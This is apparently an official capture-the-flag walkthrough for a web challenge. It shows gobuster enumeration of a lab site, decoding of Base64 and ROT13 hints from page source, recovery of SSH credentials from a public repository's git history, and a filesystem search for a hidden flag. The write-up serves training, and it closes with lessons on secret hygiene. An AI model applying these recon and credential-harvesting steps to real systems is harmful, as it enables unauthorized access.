<!--
  CYBERSENSEI-EH — Official Walkthrough
  Dionz Academy 1 (User)
  Flag format: sensei{...}
-->

---

# Dionz Academy 1: User (!)

| Field              | Details                              |
|--------------------|--------------------------------------|
| **Category**       | `Web`              |
| **Difficulty**     | `Medium`                             |
| **Points**         | `300 pts`                            |
| **Author**         | `Mr. Kanyoko`                       |
| **Flag**           | `sensei{vib3_c0ding_1s_g00d_but_dangerous}` |

---

## Synopsis (!)

Dionz Coding Academy looks like a normal learning site. The path is nested web recon → page-source clues → OSINT a public GitHub repo → dig past decoy commits for real SSH creds → log in on a non-default port → ignore the home decoy flag and pull the real user flag from a hidden path. Privilege escalation is covered in **Dionz Academy 2**.

---

## Skills Required (!)

- Web directory enumeration (gobuster) and wordlist choice
- Viewing HTML page source
- Basic cipher recognition (ROT13 / Base64)
- OSINT for related public GitHub projects
- Git history forensics (`git log`, `git show`)
- SSH on a non-default port

## Skills Learned (!)

- Small wordlists miss interesting paths — retry with a fuller list
- Nested dirbusting under `/encode/` matters
- HEAD credentials can be decoys; older commits may hold the real password
- A home `user.txt` can still be fake

---

## Environment Setup (*)

| Service | Address |
|---------|---------|
| Website | `http://13.51.44.198:8107/` |
| Challenge SSH | port `2022` (hinted in page source during recon) |

**Tools Used:**

| Tool | Purpose |
|------|---------|
| `Browser` | Site + View Source |
| `gobuster` | Directory discovery |
| `tr` / CyberChef / dcode.fr | ROT13 / Base64 |
| `git` | Clone + history |
| `ssh` | Login as lab user |

---

## Enumeration (!)

### Initial Reconnaissance (!)

Open the given site:

`http://13.51.44.198:8107/`

Landing page looks legitimate — Home / Courses / About, academy branding, no obvious secrets in the UI.

![Dionz Academy landing page](images/01-landing.png)

**Key observations:**

1. Public pages are mostly cosmetic
2. No GitHub link on the site; OSINT comes later
3. Theme (“vibe coding”) hints at messy engineering habits

### Pass 1: Directory brute the root (!)

Start with a common wordlist. A small list may only return static asset folders:

```bash
gobuster dir -u http://13.51.44.198:8107/ \
  -w /usr/share/wfuzz/wordlist/general/common.txt
# /assets /css /js  — not enough
```

Retry with a larger list (`dirb` common):

```bash
gobuster dir -u http://13.51.44.198:8107/ \
  -w /usr/share/dirb/wordlists/common.txt
# /encode (Status: 301)
```

![Gobuster finds /encode after switching wordlists](images/02-gobuster-encode.png)

Open `http://13.51.44.198:8107/encode/`.

Workshop clutter, revoked API key jokes, and a “trophy” hex blob — rabbit holes. Keep going.

![/encode/ campus sandbox page](images/03-encode-page.png)

### View source on `/encode/` — SSH port hint (!)

View page source. Under the AI-trap comment sits a Base64 `lab-note`:

![Page source on /encode/ with lab-note](images/04-encode-source-labnote.png)

```bash
echo 'Zm9yIHRoaXMgY2hhbGxlbmdlLCB0byBnYWluIHNzaCBhY2Nlc3MgdXNlOiAyMDIyIGFzIHlvdXIgcG9ydA==' | base64 -d
```

```
for this challenge, to gain ssh access use: 2022 as your port
```

Remember port **2022** for later.

### Pass 2: Brute under `/encode/` (!)

Do not stop at the first interesting folder:

```bash
gobuster dir -u http://13.51.44.198:8107/encode/ \
  -w /usr/share/dirb/wordlists/common.txt
# /showcode (Status: 301)
```

![Gobuster finds /encode/showcode](images/05-gobuster-showcode.png)

Open `http://13.51.44.198:8107/encode/showcode/`.

A joke mini-console — entertainment only.

![showcode mini console with tech jokes](images/06-showcode-console.png)

### View source on `/encode/showcode/` — usernames (!)

In the HTML comments, an unlabeled list (looks “encoded”, no cipher named on the page):

![Page source ROT13 username list](images/07-showcode-source-users.png)

```text
puevfgvar
xvorf
btreb
zhevss
jrer
Ngvrab
Zbgnaln
Zbxnlb
```

Decode with terminal, CyberChef, dcode.fr, etc. (ROT13):

```bash
for w in puevfgvar xvorf btreb zhevss jrer Ngvrab Zbgnaln Zbxnlb; do
  echo "$w -> $(echo "$w" | tr 'A-Za-z' 'N-ZA-Mn-za-m')"
done
```

![ROT13 decode of the username list](images/08-rot13-decode.png)

Correct plaintext roster:

| Encoded | Plain |
|---------|-------|
| puevfgvar | christine |
| xvorf | kibet |
| btreb | ogero |
| **zhevss** | **murife** |
| jrer | were |
| Ngvrab | Atieno |
| Zbgnaln | Motanya |
| Zbxnlb | Mokaya |

Keep **murife** as the likely SSH user.

---

## Vulnerability Analysis (!)

### Finding the Bug (!)

No classic web RCE. The chain is operational:

1. Hidden paths leak a username set
2. A public GitHub project related to the academy leaked passwords in git history
3. Later “cleanup” commits only swap in decoy passwords on HEAD

**Root cause:** Secrets committed during vibe-coding, then “fixed” without scrubbing history.

---

## Exploitation (!)

### Step 1: OSINT the GitHub repo (!)

Search public GitHub / web for names like `dionz_academy` / Dionz Coding Academy. Land on:

`https://github.com/rkanyoko/dionz_academy`

![GitHub repo rkanyoko/dionz_academy](images/09-github-repo.png)

Clone and inspect history:

```bash
git clone https://github.com/rkanyoko/dionz_academy.git
cd dionz_academy
git log --oneline
```

![git clone and git log --oneline](images/10-git-clone-log.png)

Newest commits include panic-looking messages:

- `ooh shiet shiet` (HEAD)
- `ohh shiet`
- …
- `updated the database` ← interesting

### Step 2: HEAD decoy password fails (*)

HEAD `data/db_config.json` (after the “ooh shiet shiet” cover-up) shows a believable password such as `tumbler_l0v3r`. Trying it on SSH fails:

```bash
ssh -p 2022 murife@13.51.44.198
# password: tumbler_l0v3r
# Permission denied
```

![SSH fails with HEAD decoy password tumbler_l0v3r](images/11-ssh-decoy-password-fail.png)

### Step 3: Recover real creds from history (!)

```bash
git log --oneline --reverse
git show 57c1359:data/db_config.json
```

```json
{
  "host": "127.0.0.1",
  "database": "dionz_lab",
  "demo_login": {
    "username": "murife",
    "password": "d0ntrunMUr1fe"
  }
}
```

Login with the historical password:

```bash
ssh -p 2022 murife@13.51.44.198
# password: d0ntrunMUr1fe
```

![git show of updated-the-database commit and successful SSH](images/12-git-history-real-creds-ssh.png)

### Getting the Flag (!)

Home looks like an easy win:

```bash
ls
cat user.txt
# sensei{kud0s_I_am_th3_flag}   ← DECOY — do not submit
```

Search the filesystem for other `user.txt` files:

```bash
find / -name 'user.txt' 2>/dev/null
# /home/murife/user.txt
# /.cybercc/.sensei/user.txt
```

```bash
cat /.cybercc/.sensei/user.txt
```

**Output:**

```
sensei{vib3_c0ding_1s_g00d_but_dangerous}
```

![Home decoy flag vs real flag under /.cybercc/.sensei/](images/13-decoy-and-real-user-flag.png)

---

## Mitigation / Lessons Learned (*)

- **Vulnerability:** Credential leakage via public git history
- **Fix:** Never commit secrets; rotate anything that was pushed; use secret scanning
- **Takeaway:** “ooh shiet” commits do not erase history — dig older revisions

---

## References (*)

- [Git revision selection](https://git-scm.com/book/en/v2/Git-Tools-Revision-Selection)
- [gobuster](https://github.com/OJ/gobuster)
- [ROT13](https://en.wikipedia.org/wiki/ROT13)

---

> *"The newest commit is a story the author wants you to believe. History is the story that actually happened."*
>
>  Mr.Kanyoko | CYBERSENSEI-EH
